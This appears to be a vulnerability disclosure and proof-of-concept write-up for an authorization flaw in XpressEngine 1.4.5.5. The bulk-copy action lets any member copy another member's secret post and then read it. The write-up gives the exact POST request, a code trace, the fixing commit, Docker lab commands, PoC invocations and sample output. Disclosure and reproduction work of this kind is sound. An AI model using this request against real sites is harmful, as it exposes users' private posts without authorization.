# XE 1.4.x Bulk Copy → Reading Someone Else's Secret Post (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.4.5.5 (1.4.x, before the 1.4.5.10 merge) |
| Platform | PHP web application (OS independent) |
| Tested On | XE 1.4.5.5 + Board EX 0.9.3 (vulnerable), 1.5.0.8 (fixed), PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

**Any member account** can call the admin feature "copy selected posts" on someone else's secret post,
become the owner of the copy, and read its body.

| | Details | Affected versions | Fix |
|---|---|---|---|
| Bulk copy | `procDocumentManageCheckedDocument` checks only that the caller is logged in, not that they own or manage each post | confirmed on 1.4.5.5 | [`a0d57a3`](https://github.com/xpressengine/xe-core/commit/a0d57a320fc0b21a5f2241d76dfcf90c419a45f4) (2011-09-22, "merge with 1.4.5 branch(1.4.5.10)"), included in every version from 1.5.0 |

## How it works

```
POST /index.php
module=document&act=procDocumentManageCheckedDocument&type=copy&cart=<post number>&target_module=<board module_srl>
```

1. [The action is registered in the module config as "any member may run it"](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/conf/module.xml#L11)
2. [The function itself also checks only that the caller is logged in](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L1567-L1568)
3. [With `type=copy`, the posts in `cart` are copied into `target_module`](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L1619-L1622)
4. [The copy reads the whole original post and registers it as a new post. Whether the requester may read the original is never checked](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.admin.controller.php#L181-L220)
5. [The session that registers a post is granted rights on it](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L254) ([`addGrant`](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.controller.php#L135-L137))
6. [`isGranted()` returns true when that session value exists](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.item.php#L65-L66), so [the body is printed even though the copy is still a secret post](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/document/document.item.php#L259)

[The fixed version](https://github.com/xpressengine/xe-core/blob/22591f44b0a27a8e7a9a895e398ac78b822fb6ce/modules/document/document.controller.php#L1597-L1603) checks `isGranted()` for every post in `cart`.

`type=move`, `type=delete` and `type=trash` of the same function go through the same check only on 1.4.5.5.

| Version | Result |
|---|---|
| 1.4.5.5 (+ Board EX 0.9.3) | copy created, body read |
| 1.5.0.8 | "You do not have permission to access." |

## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until both lines show "XE installed"

# 1.4.5.5 + Board EX (log in with the user id)
python3 poc.py http://127.0.0.1:8221 --document-srl 900001 --board-srl 900000 --user attacker --password attacker-password
# 1.5.0.8 (log in with the email address) -> refused
python3 poc.py http://127.0.0.1:8222 --document-srl 900001 --board-srl 63 --user attacker@example.com --password attacker-password

docker compose down -v
```

Example output (1.4.5.5):

```
[+] Logged in as attacker
[*] Original 900001 opened directly: the body is hidden
[+] A copy was created: post 59
[+] Body of the copy:
    LAB-SECRET-BODY: the refund account is 000-0000-0000.
```

Example output (1.5.0.8):

```
[+] Logged in as attacker@example.com
[*] Original 900001 opened directly: the body is hidden
[-] Not copied: You do not have permission to access.
```

The PoC leaves one copied post on the board. The lab has a secret post 900001 written by the member `victim` and a member `attacker` with no special rights. All of it is made-up data.

The 1.4.x core has no board module (it joined the core in 2014), so the 1.4.5.5 lab adds the third-party board Board EX 0.9.3. The vulnerable code is the core document module; the board is only used to read the copy.

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.
The reproduction environment is deliberately vulnerable, outdated software, so do not expose it publicly.
